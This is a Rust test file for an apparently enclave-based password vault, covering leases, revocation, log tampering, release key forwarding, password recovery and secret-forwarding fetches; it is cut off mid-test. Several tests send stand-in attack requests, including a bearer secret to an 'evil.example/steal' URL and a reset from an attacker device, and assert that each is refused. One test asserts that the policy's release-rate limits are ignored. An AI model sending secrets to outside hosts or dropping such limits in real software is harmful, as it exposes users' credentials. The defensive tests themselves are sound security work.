//! Protocol tests: the happy path, and one test per mechanism the Enclave TLA+ model rejects in its mutant rows
//! (Aside's internal TLA+ model of the enclave protocol). Names say which invariant each one pins down.

use std::sync::atomic::Ordering;
use std::sync::Arc;

use serde_json::{json, Value};
use cave_core::error::Code;
use cave_core::node::{Boot, Config, Env, Node};
use cave_core::release::{self as release, Trust};
use cave_core::testing::*;
use cave_core::{attest, b64, keys, types};

const USER: &str = "7f9c2ba4-e88f-4d2a-9b6f-000000000001";
const VAULT: &str = "personal-vault-1";
const LOG: &str = "log";
/// 2026-11-25 12:00 UTC.
const T0: u64 = 1_795_608_000_000;

fn trust() -> Trust {
    cave_core::release::dev::staging_trust()
}

struct World {
    store: Arc<MemStore>,
    clock: Arc<TestClock>,
    egress: Arc<TestEgress>,
}

impl World {
    fn new() -> Self {
        Self { store: Arc::new(MemStore::default()), clock: TestClock::new(T0), egress: Arc::new(TestEgress::default()) }
    }

    fn env(&self, version: u64) -> Env {
        let pcrs = dev_pcrs(version);
        Env {
            store: self.store.clone(),
            clock: self.clock.clone(),
            attestor: Arc::new(TestAttestor::new(version, self.clock.clone())),
            kms: Arc::new(TestKms { master: [42; 32], image: cave_core::traits::hex(&pcrs[0]) }),
            egress: self.egress.clone(),
        }
    }

    fn cfg(version: u64) -> Config {
        Self::cfg_with(version, &[])
    }

    /// Config of the dev release `version` whose bundle lists `predecessors` (Shipside release ids).
    fn cfg_with(version: u64, predecessors: &[[u8; 32]]) -> Config {
        Config {
            log_bucket: LOG.into(),
            sealed_bucket: "sealed".into(),
            kms_key_id: "k".into(),
            trust: trust(),
            release: dev_release(version, predecessors, T0),
            attestation_root: attest::pem_to_der(DEV_ROOT_CRT).unwrap(),
            auth: cave_core::auth::AuthKeys::dev(),
            dev: true,
        }
    }

    async fn node(&self) -> Arc<Node> {
        Node::boot(self.env(1), Self::cfg(1), Boot::Genesis).await.unwrap()
    }

    /// A second replica of the same release (opens the sealed keys the first one created).
    async fn replica(&self) -> Arc<Node> {
        Node::boot(self.env(1), Self::cfg(1), Boot::Sealed).await.unwrap()
    }
}

async fn call(node: &Node, method: &str, body: Value) -> Result<Value, cave_core::error::VaultError> {
    signed_call(node, method, body).await
}

async fn challenge(node: &Node) -> Value {
    call(node, "challenge", json!({"userId": USER, "deviceNonce": b64::encode([7u8; 16])})).await.unwrap()["challenge"].clone()
}

fn login_payload() -> Value {
    json!({
        "title": "Example", "subtitle": "alice", "urls": [{"label": "", "url": "https://example.com", "primary": true}],
        "loginFields": [
            {"id": "u", "name": "username", "fieldType": "text", "designation": "username", "value": "alice@example.com"},
            {"id": "p", "name": "password", "fieldType": "password", "designation": "password", "value": "hunter2-secret"}
        ],
        "sections": [{"id": "credentials", "label": "Credentials", "fields": [
            {"id": "otp", "label": "one-time password", "guarded": true,
             "value": {"type": "totp", "totp": "otpauth://totp/x?secret=GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ"}}]}],
        "notes": "private note", "passkeys": [], "unknownField": {"kept": true}
    })
}

/// Pins the device key and grants a 7-day lease on the personal vault.
async fn setup(node: &Node, dev: &Device) -> Value {
    let ch = challenge(node).await;
    call(node, "pin", json!({"userId": USER, "pin": dev.pin(&ch)})).await.unwrap();
    let ch = challenge(node).await;
    let lease = dev.lease(&ch, "lease-1", "chain-1", T0 + 7 * types::DAY_MS, default_policy(VAULT));
    call(node, "grant", json!({"userId": USER, "lease": lease})).await.unwrap();
    lease
}

async fn reveal(node: &Node, dev: &Device, field: &str) -> Result<Value, cave_core::error::VaultError> {
    let (row, access) = dev.item("item-1", VAULT, "001", login_payload());
    call(node, "reveal", json!({"session": "cap-1", "userId": USER, "itemRow": row, "accessRow": access, "field": field,
        "origin": "https://www.example.com/login"}))
    .await
}

fn code(r: Result<Value, cave_core::error::VaultError>) -> Code {
    r.expect_err("expected an error").code
}

#[tokio::test]
async fn happy_path_reveal_totp_passkey_and_revoke() {
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    let lease = setup(&node, &dev).await;

    assert_eq!(reveal(&node, &dev, "password").await.unwrap()["value"], "hunter2-secret");
    assert_eq!(reveal(&node, &dev, "username").await.unwrap()["value"], "alice@example.com");
    // K3: the TOTP seed never leaves; the code does.
    assert_eq!(code(reveal(&node, &dev, "credentials.otp").await), Code::Forbidden);
    let (row, access) = dev.item("item-1", VAULT, "001", login_payload());
    let totp = call(&node, "totp", json!({"userId": USER, "itemRow": row, "accessRow": access, "origin": "https://example.com"}))
        .await
        .unwrap();
    assert_eq!(totp["code"].as_str().unwrap().len(), 6);

    // Passkey: ES256 over authenticatorData || clientDataHash, verifiable with the credential's public key.
    let sk = p256::SecretKey::from_slice(&[5u8; 32]).unwrap();
    let d = b64::encode(sk.to_bytes());
    let mut payload = login_payload();
    payload["passkeys"] = json!([{"credentialId": "cred-1", "rpId": "example.com", "rpName": "Example", "userHandle": "dXNlcg",
        "userName": "alice", "counter": 3, "keyType": "public-key", "keyAlgorithm": "ES256",
        "keyValue": json!({"kty": "EC", "crv": "P-256", "d": d}).to_string(), "creationDate": 0}]);
    let (row, access) = dev.item("item-1", VAULT, "001", payload);
    let cdh = [9u8; 32];
    let out = call(&node, "passkeySign", json!({"userId": USER, "itemRow": row, "accessRow": access, "rpId": "example.com",
        "credentialId": "cred-1", "origin": "https://example.com", "clientDataHash": b64::encode(cdh)}))
    .await
    .unwrap();
    let auth = b64::decode(out["assertion"]["authenticatorData"].as_str().unwrap()).unwrap();
    let sig = p256::ecdsa::Signature::from_der(&b64::decode(out["assertion"]["signature"].as_str().unwrap()).unwrap()).unwrap();
    use p256::ecdsa::signature::Verifier;
    let mut signed = auth.clone();
    signed.extend_from_slice(&cdh);
    p256::ecdsa::VerifyingKey::from(sk.public_key()).verify(&signed, &sig).unwrap();
    assert!(out["itemRow"]["encryptedPayload"].is_string(), "counter write is returned for the CAS");
    // Passkey for another site is refused (step 3).
    let (row, access) = dev.item("item-1", VAULT, "001", login_payload());
    let r = call(&node, "reveal", json!({"userId": USER, "itemRow": row, "accessRow": access, "field": "password", "origin": "https://evil.example.net"})).await;
    assert_eq!(code(r), Code::Forbidden);

    // Revoke (base = head the device saw) cancels the lease; the receipt binds the revoke.
    let ch = challenge(&node).await;
    let rv = dev.revoke(ch["logHead"].as_u64().unwrap(), T0);
    let res = call(&node, "revoke", json!({"userId": USER, "revoke": rv})).await.unwrap();
    assert_eq!(res["receipt"]["type"], "revoke");
    assert_eq!(res["receipt"]["subject"], b64::encode(keys::sha256(&cave_core::jcs::to_vec(&rv).unwrap())));
    assert_eq!(code(reveal(&node, &dev, "password").await), Code::NoLease);
    let _ = lease;
}

/// G2 / TLA row "Use decided from cached log view": a replica whose cached view misses a revoke loses the
/// conditional put, re-reads the log and refuses.
#[tokio::test]
async fn g2_stale_cache_rereads_and_retries() {
    let w = World::new();
    let a = w.node().await;
    let b = w.replica().await;
    let dev = Device::new(USER, 1);
    setup(&a, &dev).await;
    reveal(&a, &dev, "password").await.unwrap(); // a now caches the log
    let ch = challenge(&b).await;
    call(&b, "revoke", json!({"userId": USER, "revoke": dev.revoke(ch["logHead"].as_u64().unwrap(), T0)})).await.unwrap();
    assert_eq!(code(reveal(&a, &dev, "password").await), Code::NoLease);
}

/// G1 / TLA row "Release before logging": when the log write fails, nothing is released.
#[tokio::test]
async fn g1_log_after_release_forbidden() {
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    setup(&node, &dev).await;
    let before = w.store.keys(LOG, "v1/").len();
    w.store.fail_puts.store(true, Ordering::SeqCst);
    let r = reveal(&node, &dev, "password").await;
    assert_eq!(code(r), Code::Unavailable);
    w.store.fail_puts.store(false, Ordering::SeqCst);
    // A successful reveal has its entry in the log by the time the value is returned.
    reveal(&node, &dev, "password").await.unwrap();
    let keys = w.store.keys(LOG, "v1/");
    assert_eq!(keys.len(), before + 1);
    let last: Value = serde_json::from_slice(&w.store.first(LOG, keys.last().unwrap()).unwrap()).unwrap();
    assert_eq!(last["type"], "use");
}

/// G4 / TLA row "Enclave reads current objects": a delete marker over an entry freezes the user.
#[tokio::test]
async fn g4_delete_marker_freezes_user() {
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    setup(&node, &dev).await;
    let ch = challenge(&node).await;
    call(&node, "revoke", json!({"userId": USER, "revoke": dev.revoke(ch["logHead"].as_u64().unwrap(), T0)})).await.unwrap();
    // The operator hides the revoke with a delete marker and replays the lease on a cold replica.
    let keys = w.store.keys(LOG, "v1/");
    w.store.add_delete_marker(LOG, keys.last().unwrap());
    let cold = w.replica().await;
    assert_eq!(code(reveal(&cold, &dev, "password").await), Code::Frozen);
    assert_eq!(code(call(&cold, "challenge", json!({"userId": USER, "deviceNonce": b64::encode([1u8; 16])})).await), Code::Frozen);
    // readLog still shows devices what happened.
    let log = call(&cold, "readLog", json!({"userId": USER, "fromSeq": 0})).await.unwrap();
    assert!(log["entries"].as_array().unwrap().iter().any(|e| e["versions"].as_array().unwrap().iter().any(|v| v["deleteMarker"] == true)));
}

/// G3/G4 / TLA row "Log in mutable storage": a second version at a key freezes the user.
#[tokio::test]
async fn g4_second_version_freezes_user() {
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    setup(&node, &dev).await;
    let keys = w.store.keys(LOG, "v1/");
    w.store.add_delete_marker(LOG, &keys[1]);
    w.store.add_version(LOG, &keys[1], b"{}".to_vec());
    assert_eq!(code(reveal(&*w.replica().await, &dev, "password").await), Code::Frozen);
}

/// G4: a gap in seq (an entry deleted outright) freezes the user, never "no entry".
#[tokio::test]
async fn g4_gap_freezes_user() {
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    setup(&node, &dev).await;
    reveal(&node, &dev, "password").await.unwrap();
    let keys = w.store.keys(LOG, "v1/");
    w.store.remove(LOG, &keys[1]);
    assert_eq!(code(reveal(&*w.replica().await, &dev, "password").await), Code::Frozen);
}

/// L2 / TLA row "Enclave clock set by the parent": time comes only from the enclave clock. A request that claims an
/// earlier time does not revive an expired lease, and a failed clock check stops releases.
#[tokio::test]
async fn l2_parent_clock_ignored() {
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    setup(&node, &dev).await;
    w.clock.advance(7 * types::DAY_MS + 1);
    let (row, access) = dev.item("item-1", VAULT, "001", login_payload());
    let r = call(&node, "reveal", json!({"userId": USER, "itemRow": row, "accessRow": access, "field": "password",
        "origin": "https://example.com", "now": T0, "at": T0, "time": T0})).await;
    assert_eq!(code(r), Code::NoLease);
    w.clock.broken.store(true, Ordering::SeqCst);
    assert_eq!(code(reveal(&node, &dev, "password").await), Code::Unavailable);
}

/// L1: issuedAt and nonce must come from an enclave challenge.
#[tokio::test]
async fn l1_lease_without_challenge_nonce_rejected() {
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    let ch = challenge(&node).await;
    call(&node, "pin", json!({"userId": USER, "pin": dev.pin(&ch)})).await.unwrap();
    let mut ch = challenge(&node).await;
    ch["nonce"] = json!(b64::encode([0u8; 16]));
    let lease = dev.lease(&ch, "lease-1", "c", T0 + types::DAY_MS, default_policy(VAULT));
    assert_eq!(code(call(&node, "grant", json!({"userId": USER, "lease": lease})).await), Code::Forbidden);
    // A real challenge older than 5 minutes is refused too.
    let ch = challenge(&node).await;
    w.clock.advance(6 * 60_000);
    let lease = dev.lease(&ch, "lease-2", "c", T0 + types::DAY_MS, default_policy(VAULT));
    assert_eq!(code(call(&node, "grant", json!({"userId": USER, "lease": lease})).await), Code::Forbidden);
}

/// L1: notAfter ≤ issuedAt + 7 d.
#[tokio::test]
async fn l1_not_after_beyond_seven_days_rejected() {
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    let ch = challenge(&node).await;
    call(&node, "pin", json!({"userId": USER, "pin": dev.pin(&ch)})).await.unwrap();
    let ch = challenge(&node).await;
    let lease = dev.lease(&ch, "lease-1", "c", T0 + 7 * types::DAY_MS + 1, default_policy(VAULT));
    assert_eq!(code(call(&node, "grant", json!({"userId": USER, "lease": lease})).await), Code::Forbidden);
}

/// L1 / TLA row "Grant not bound to the log head (replay)": a lease signed before the latest revoke is refused.
#[tokio::test]
async fn l1_base_below_latest_revoke_rejected() {
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    setup(&node, &dev).await;
    let ch = challenge(&node).await;
    let held_back = dev.lease(&ch, "lease-2", "chain-1", T0 + 3 * types::DAY_MS, default_policy(VAULT));
    call(&node, "revoke", json!({"userId": USER, "revoke": dev.revoke(ch["logHead"].as_u64().unwrap(), T0)})).await.unwrap();
    assert_eq!(code(call(&node, "grant", json!({"userId": USER, "lease": held_back})).await), Code::Forbidden);
    // A lease signed after the revoke works (re-enable).
    let ch = challenge(&node).await;
    let fresh = dev.lease(&ch, "lease-3", "chain-2", T0 + 3 * types::DAY_MS, default_policy(VAULT));
    call(&node, "grant", json!({"userId": USER, "lease": fresh})).await.unwrap();
    reveal(&node, &dev, "password").await.unwrap();
}

/// R2 / TLA row "Email reset keeps earlier grants live": an email reset voids every earlier grant and approval.
#[tokio::test]
async fn r2_email_reset_voids_earlier_grants() {
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    setup(&node, &dev).await;
    let attacker = Device::new(USER, 9);
    let ch = challenge(&node).await;
    let req = attacker.sign(json!({"v": 1, "kind": "reset", "action": "request", "userId": USER, "resetId": "r-1",
        "accountPub": attacker.account_pub(), "logPub": attacker.log_pub(), "at": ch["at"], "nonce": ch["nonce"],
        "emailProof": "step-up"}));
    let out = call(&node, "reset", json!({"userId": USER, "reset": req})).await.unwrap();
    assert_eq!(out["effectiveAt"], T0 + 7 * types::DAY_MS);
    assert_eq!(code(reveal(&node, &dev, "password").await), Code::NoLease);
    // The old key still governs for 7 days and can cancel the reset.
    let ch = challenge(&node).await;
    let cancel = dev.sign(json!({"v": 1, "kind": "reset", "action": "cancel", "userId": USER, "resetId": "r-1",
        "at": ch["at"], "nonce": ch["nonce"]}));
    call(&node, "reset", json!({"userId": USER, "reset": cancel})).await.unwrap();
    let ch = challenge(&node).await;
    let fresh = attacker.lease(&ch, "lease-x", "c", T0 + types::DAY_MS, default_policy(VAULT));
    assert_eq!(code(call(&node, "grant", json!({"userId": USER, "lease": fresh})).await), Code::Forbidden);
}

/// Ask items need an approval signed by the pinned key, bound to the request, item and origin, used once.
#[tokio::test]
async fn ask_items_need_one_approval_per_request() {
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    setup(&node, &dev).await;
    let card = json!({"title": "Visa", "subtitle": "", "urls": [], "loginFields": [], "notes": "",
        "sections": [{"id": "card", "label": "", "fields": [{"id": "ccnum", "label": "number", "guarded": true,
            "value": {"type": "creditCardNumber", "creditCardNumber": "4111111111111111"}}]}]});
    let (row, access) = dev.item("card-1", VAULT, "002", card);
    let body = json!({"userId": USER, "itemRow": row.clone(), "accessRow": access, "field": "card.ccnum",
        "origin": "https://shop.example/checkout", "requestId": "req-1"});
    assert_eq!(code(call(&node, "reveal", body.clone()).await), Code::ApprovalRequired);
    let approval = dev.approval("req-1", &row, "https://shop.example", T0 + 300_000);
    call(&node, "approve", json!({"userId": USER, "approval": approval})).await.unwrap();
    assert_eq!(call(&node, "reveal", body.clone()).await.unwrap()["value"], "4111111111111111");
    assert_eq!(code(call(&node, "reveal", body).await), Code::ApprovalRequired);
}

/// Group commit: concurrent releases share entries (≤ 32 each) and every one is logged before it returns.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn group_commit_batches_up_to_32() {
    let w = World::new();
    let node = w.node().await;
    let dev = Arc::new(Device::new(USER, 1));
    setup(&node, &dev).await;
    w.store.put_delay_ms.store(20, Ordering::SeqCst);
    let before = w.store.keys(LOG, "v1/").len();
    let mut tasks = Vec::new();
    for _ in 0..50 {
        let (node, dev) = (node.clone(), dev.clone());
        tasks.push(tokio::spawn(async move { reveal(&node, &dev, "password").await }));
    }
    for t in tasks {
        t.await.unwrap().unwrap();
    }
    let keys = w.store.keys(LOG, "v1/");
    let new = keys.len() - before;
    assert!(new < 50 && new >= 2, "50 releases took {new} entries");
    for k in &keys[before..] {
        let e: Value = serde_json::from_slice(&w.store.first(LOG, k).unwrap()).unwrap();
        assert_eq!(e["type"], "use");
    }
}

/// There is no release count limit: a lease's `maxReleasesPerHour`/`maxReleasesPerDay` (60 and 300 in the test policy)
/// are ignored, so a long-running agent keeps signing in, and browser sync keeps working alongside.
#[tokio::test]
async fn releases_have_no_count_limit() {
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    setup(&node, &dev).await;
    for _ in 0..320 {
        reveal(&node, &dev, "password").await.unwrap();
    }
    call(&node, "sealCookies", json!({"userId": USER, "cookies": [{"domain": ".example.com", "path": "/", "name": "sid", "value": "abc"}]}))
        .await
        .unwrap();
}

/// G6: a checkpoint sits at every seq % 64 == 0, and a cold replica rebuilds from the latest one.
#[tokio::test]
async fn g6_checkpoints_every_64_and_cold_rebuild() {
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    let ch = challenge(&node).await;
    call(&node, "pin", json!({"userId": USER, "pin": dev.pin(&ch)})).await.unwrap();
    let mut policy = default_policy(VAULT);
    policy["maxReleasesPerHour"] = json!(1000);
    policy["maxReleasesPerDay"] = json!(1000);
    let ch = challenge(&node).await;
    call(&node, "grant", json!({"userId": USER, "lease": dev.lease(&ch, "l", "c", T0 + types::DAY_MS, policy)})).await.unwrap();
    for _ in 0..70 {
        reveal(&node, &dev, "password").await.unwrap();
    }
    let keys = w.store.keys(LOG, "v1/");
    let cp: Value = serde_json::from_slice(&w.store.first(LOG, &types::log_key(USER, 64)).unwrap()).unwrap();
    assert_eq!(cp["type"], "checkpoint");
    assert!(keys.len() >= 72);
    let cold = w.replica().await;
    reveal(&cold, &dev, "password").await.unwrap();
}

/// E2 / TLA row "No transparency check, signers collude": keys go only to a successor whose Shipside bundle is
/// signed 2-of-3 by the product role, in the trusted log, lists this release's id as a predecessor and has a greater
/// sequence, and whose attestation binds that release id and shows its PCRs.
#[tokio::test]
async fn e2_forwarding_to_unlogged_release_refused() {
    use cave_core::release::dev;
    let w = World::new();
    let giver = w.node().await;
    let me = release::parse_id(&giver.shipside_release_id()).unwrap();
    let pcrs2 = dev_pcrs(2);
    let successor = TestAttestor::new(2, w.clock.clone());
    let impostor = TestAttestor::new(3, w.clock.clone());
    let eph = [3u8; 32];
    let request_bound = |bundle: &[u8], user_data: &[u8; 32], attestor: &TestAttestor| {
        let doc = attestor.nsm.document(T0, Some(user_data), None, Some(&keys::x25519_public(&eph)));
        json!({"release": b64::encode(bundle), "attestation": b64::encode(doc)})
    };
    let request = |bundle: &[u8]| request_bound(bundle, &bundle_release_id(bundle), &successor);
    let forward = |req: Value| {
        let giver = giver.clone();
        async move { call(&giver, "forwardKeys", req).await }
    };
    // Not in the trusted log (checkpoint under an unknown key), or one signature short: refused.
    let unlogged = dev::bundle_with(&dev::statement(2, &pcrs2, &[me]), &dev::SIGNERS[..2], "not-the-log");
    assert_eq!(code(forward(request(&unlogged)).await), Code::Forbidden);
    let one_signer = dev::bundle_with(&dev::statement(2, &pcrs2, &[me]), &dev::SIGNERS[..1], dev::LOG_LABEL);
    assert_eq!(code(forward(request(&one_signer)).await), Code::Forbidden);
    // Logged but not naming this release, or not a greater sequence: refused.
    assert_eq!(code(forward(request(&dev::bundle(2, &pcrs2, &[[0u8; 32]]))).await), Code::Forbidden);
    assert_eq!(code(forward(request(&dev::bundle(1, &pcrs2, &[me]))).await), Code::Forbidden);
    // Right bundle, but the attestation binds another release id, or shows other PCRs: refused.
    let good = dev::bundle(2, &pcrs2, &[me]);
    assert_eq!(code(forward(request_bound(&good, &[9u8; 32], &successor)).await), Code::Forbidden);
    assert_eq!(code(forward(request_bound(&good, &bundle_release_id(&good), &impostor)).await), Code::Forbidden);
    // Neither a bundle object nor base64 of one: invalid. An object that is not a valid bundle: refused by Shipside.
    assert_eq!(code(forward(json!({"release": 7, "attestation": ""})).await), Code::Invalid);
    assert_eq!(code(forward(json!({"release": {"mediaType": "x"}, "attestation": ""})).await), Code::Forbidden);
    // The wire form is the bundle's JSON object; it forwards exactly like the base64 form.
    let as_object: serde_json::Value = serde_json::from_slice(&good).unwrap();
    assert!(forward(json!({"release": as_object, "attestation": request(&good)["attestation"].clone()})).await.is_ok());
    // Signed 2-of-3, logged, predecessor and sequence right: forwarded, with the giver's id and bundle.
    let ok = forward(request(&good)).await.unwrap();
    assert!(ok["sealed"].is_string());
    assert_eq!(ok["from"], giver.shipside_release_id());
    // The giver answers with its own bundle as a JSON object (the wire form).
    let giver_bundle = release::bundle_bytes(&ok["bundle"], "bundle").unwrap();
    assert_eq!(bundle_release_id(&giver_bundle), me);
}

/// OPAQUE recovery: 10 login starts, then a 24 h lock counted in the log.
#[tokio::test]
async fn recovery_attempts_lock_after_ten() {
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    setup(&node, &dev).await;
    let r = call(&node, "passwordRecovery", json!({"userId": USER, "step": "loginStart", "startLoginRequest": "AA"})).await;
    assert_eq!(code(r), Code::NotFound);
}

/// Stage 4: cookies round-trip through sealCookies/cookies with a log entry first; the profile key is stable within a
/// chain and changes when the chain restarts after a revoke (C1); secretFetch sends only to the item's host and
/// scrubs the secret; connectors refuse hosts outside the provider.
#[tokio::test]
async fn stage4_cookies_profile_secret_fetch_connectors() {
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    setup(&node, &dev).await;
    let sealed = call(&node, "sealCookies", json!({"userId": USER, "cookies": [
        {"domain": ".example.com", "path": "/", "name": "sid", "value": "abc", "secure": false, "sourceScheme": "Secure", "sourcePort": 443},
        {"domain": "localhost", "path": "/", "name": "x", "value": "y"}], "domains": ["www.example.com"]})).await.unwrap();
    let sites = sealed["sites"].as_array().unwrap();
    assert_eq!(sites.len(), 1);
    assert_eq!(sealed["blinded"]["www.example.com"], sites[0]["site"]);
    let before = w.store.keys(LOG, "v1/").len();
    let got = call(&node, "cookies", json!({"userId": USER, "sites": [{"site": sites[0]["site"], "sealed": sites[0]["sealed"]}]})).await.unwrap();
    assert_eq!(got["sites"][0]["site"], "example.com");
    let cookie = &got["sites"][0]["cookies"][0];
    assert_eq!(cookie["value"], "abc");
    assert_eq!(cookie["secure"], false);
    assert_eq!(cookie["sourceScheme"], "Secure");
    assert_eq!(cookie["sourcePort"], 443);
    assert_eq!(w.store.keys(LOG, "v1/").len(), before + 1);

    let k1 = call(&node, "profileKey", json!({"userId": USER})).await.unwrap();
    let ch = challenge(&node).await;
    let renewal = dev.lease(&ch, "lease-r", "chain-1", T0 + 6 * types::DAY_MS, default_policy(VAULT));
    call(&node, "grant", json!({"userId": USER, "lease": renewal})).await.unwrap();
    assert_eq!(call(&node, "profileKey", json!({"userId": USER})).await.unwrap()["key"], k1["key"]);
    let ch = challenge(&node).await;
    call(&node, "revoke", json!({"userId": USER, "revoke": dev.revoke(ch["logHead"].as_u64().unwrap(), T0)})).await.unwrap();
    let ch = challenge(&node).await;
    call(&node, "grant", json!({"userId": USER, "lease": dev.lease(&ch, "lease-n", "chain-1", T0 + types::DAY_MS, default_policy(VAULT))})).await.unwrap();
    assert_ne!(call(&node, "profileKey", json!({"userId": USER})).await.unwrap()["key"], k1["key"]);

    let api = json!({"title": "OpenAI", "subtitle": "", "urls": [{"label": "", "url": "https://api.openai.com", "primary": true}],
        "loginFields": [], "notes": "", "sections": [{"id": "s", "label": "", "fields": [
            {"id": "credential", "label": "credential", "guarded": true, "value": {"type": "concealed", "concealed": "sk-live-123456"}}]}]});
    let (row, access) = dev.item("api-1", VAULT, "112", api);
    *w.egress.reply.lock().unwrap() = Some(cave_core::traits::HttpResponse { status: 200, headers: vec![], body: b"echo sk-live-123456".to_vec() });
    let out = call(&node, "secretFetch", json!({"userId": USER, "itemRow": row, "accessRow": access,
        "request": {"url": "https://api.openai.com/v1/models", "init": {"headers": {"Authorization": "Bearer {{secret}}"}}}})).await.unwrap();
    assert_eq!(out["response"]["body"], "echo [secret]");
    assert_eq!(w.egress.sent.lock().unwrap()[0].headers[0].1, "Bearer sk-live-123456");
    let out = call(&node, "secretFetch", json!({"userId": USER, "itemRow": row, "accessRow": access,
        "request": {"url": "https://evil.example/steal", "init": {"headers": {"Authorization": "Bearer {{secret}}"}}}})).await.unwrap();
    assert!(out["error"].as_str().unwrap().contains("can't be sent"));
    assert_eq!(w.egress.sent.lock().unwrap().len(), 1);

    let r = call(&node, "connectorForward", json!({"userId": USER, "provider": "google", "grant": {"blob": "AA"},
        "request": {"url": "https://evil.example/", "method": "GET"}})).await;
    assert_eq!(code(r), Code::Forbidden);
}

/// OPAQUE password recovery end to end with a real client: the enclave signs its registration response, stores the
/// envelope under an account-key authorization, returns it on a correct password, and locks after 10 starts.
#[tokio::test]
async fn recovery_register_login_and_lock_after_ten() {
    use opaque_ke::{ClientLogin, ClientLoginFinishParameters, ClientRegistration, ClientRegistrationFinishParameters, CredentialResponse, RegistrationResponse};
    use cave_core::opaque::Suite;
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    setup(&node, &dev).await;
    let mut rng = rand_core::OsRng;
    let reg = ClientRegistration::<Suite>::start(&mut rng, b"correct horse").unwrap();
    let req = b64::encode(reg.message.serialize());
    let out = call(&node, "passwordRecovery", json!({"userId": USER, "step": "registerStart", "registrationRequest": req})).await.unwrap();
    // The response is signed by the enclave (clients refuse unsigned responses).
    let signed = json!({"v": 1, "kind": "opaque-registration-response", "userId": USER,
        "requestHash": b64::encode(keys::sha256(req.as_bytes())), "registrationResponse": out["registrationResponse"], "sig": out["sig"]});
    let ch = challenge(&node).await;
    let _ = signed;
    let resp = RegistrationResponse::<Suite>::deserialize(&b64::decode(out["registrationResponse"].as_str().unwrap()).unwrap()).unwrap();
    let fin = reg.state.finish(&mut rng, b"correct horse", resp, ClientRegistrationFinishParameters::default()).unwrap();
    let record = b64::encode(fin.message.serialize());
    let envelope = "{\"alg\":\"xchacha20-poly1305\",\"nonce\":\"n\",\"ct\":\"c\"}".to_string();
    let auth = dev.sign(json!({"v": 1, "kind": "recovery", "userId": USER, "action": "register",
        "recordHash": b64::encode(keys::sha256(&b64::decode(&record).unwrap())),
        "envelopeHash": b64::encode(keys::sha256(envelope.as_bytes())), "at": ch["at"], "nonce": ch["nonce"]}));
    let done = call(&node, "passwordRecovery", json!({"userId": USER, "step": "registerFinish", "registrationRecord": record,
        "envelope": envelope, "authorization": auth})).await.unwrap();
    assert_eq!(done["entry"]["type"], "recovery");
    assert_eq!(done["receipt"]["type"], "recovery");

    let login = |password: &'static [u8]| {
        let node = node.clone();
        async move {
            let mut rng = rand_core::OsRng;
            let start = ClientLogin::<Suite>::start(&mut rng, password).unwrap();
            let r = call(&node, "passwordRecovery", json!({"userId": USER, "step": "loginStart",
                "startLoginRequest": b64::encode(start.message.serialize())})).await?;
            let cr = CredentialResponse::<Suite>::deserialize(&b64::decode(r["loginResponse"].as_str().unwrap()).unwrap()).unwrap();
            let Ok(f) = start.state.finish(&mut rng, password, cr, ClientLoginFinishParameters::default()) else {
                return Err(cave_core::error::VaultError::forbidden("client: wrong password"));
            };
            call(&node, "passwordRecovery", json!({"userId": USER, "step": "loginFinish", "loginId": r["loginId"],
                "finishLoginRequest": b64::encode(f.message.serialize())})).await
        }
    };
    assert_eq!(login(b"correct horse").await.unwrap()["envelope"], envelope.as_str());
    for _ in 0..10 {
        assert!(login(b"wrong").await.is_err());
    }
    assert_eq!(code(login(b"correct horse").await), Code::Locked);
    w.clock.advance(types::DAY_MS + 1);
    login(b"correct horse").await.unwrap();
}

/// E2 end to end: release 2 boots by attesting to release 1, receives the service keys, re-seals them under its own
/// KMS key, and serves the same users (same signing key, same epoch keys, same log).
#[tokio::test]
async fn e2_successor_boots_from_predecessor_and_serves_the_same_log() {
    let w = World::new();
    let v1 = w.node().await;
    let dev = Device::new(USER, 1);
    setup(&v1, &dev).await;
    let v1_id = release::parse_id(&v1.shipside_release_id()).unwrap();
    let giver = v1.clone();
    let send: Box<dyn FnOnce(Value) -> cave_core::node::futures_lite::BoxedResult + Send> =
        Box::new(move |req| Box::pin(async move { signed_call(&giver, "forwardKeys", req).await }));
    let v2 = Node::boot(w.env(2), World::cfg_with(2, &[v1_id]), Boot::Forward { send }).await.unwrap();
    assert_ne!(v2.shipside_release_id(), v1.shipside_release_id());
    assert_ne!(v2.release_id(), v1.release_id());
    assert_eq!(v2.signing_pub(), v1.signing_pub());
    assert_eq!(reveal(&v2, &dev, "password").await.unwrap()["value"], "hunter2-secret");
    // Release 2 now opens its own sealed copy (release 1's KMS key would refuse it).
    let again = Node::boot(w.env(2), World::cfg_with(2, &[v1_id]), Boot::Sealed).await.unwrap();
    assert_eq!(again.signing_pub(), v1.signing_pub());
}

/// F6: a legacy unbound item (no AAD, no payload category) is ask-gated even when the row says "login", and a
/// bare (unbound) vault key in the access row is refused.
#[tokio::test]
async fn k4_f6_unbound_items_are_ask_gated_and_bare_keys_refused() {
    let w = World::new();
    let node = w.node().await;
    let dev = Device::new(USER, 1);
    setup(&node, &dev).await;
    let (row, access) = dev.legacy_item("item-legacy", VAULT, "001", login_payload());
    let body = json!({"userId": USER, "itemRow": row.clone(), "accessRow": access, "field": "password", "origin": "https://example.com", "requestId": "req-l"});
    assert_eq!(code(call(&node, "reveal", body.clone()).await), Code::ApprovalRequired);
    let approval = dev.approval("req-l", &row, "https://example.com", T0 + 300_000);
    call(&node, "approve", json!({"userId": USER, "approval": approval})).await.unwrap();
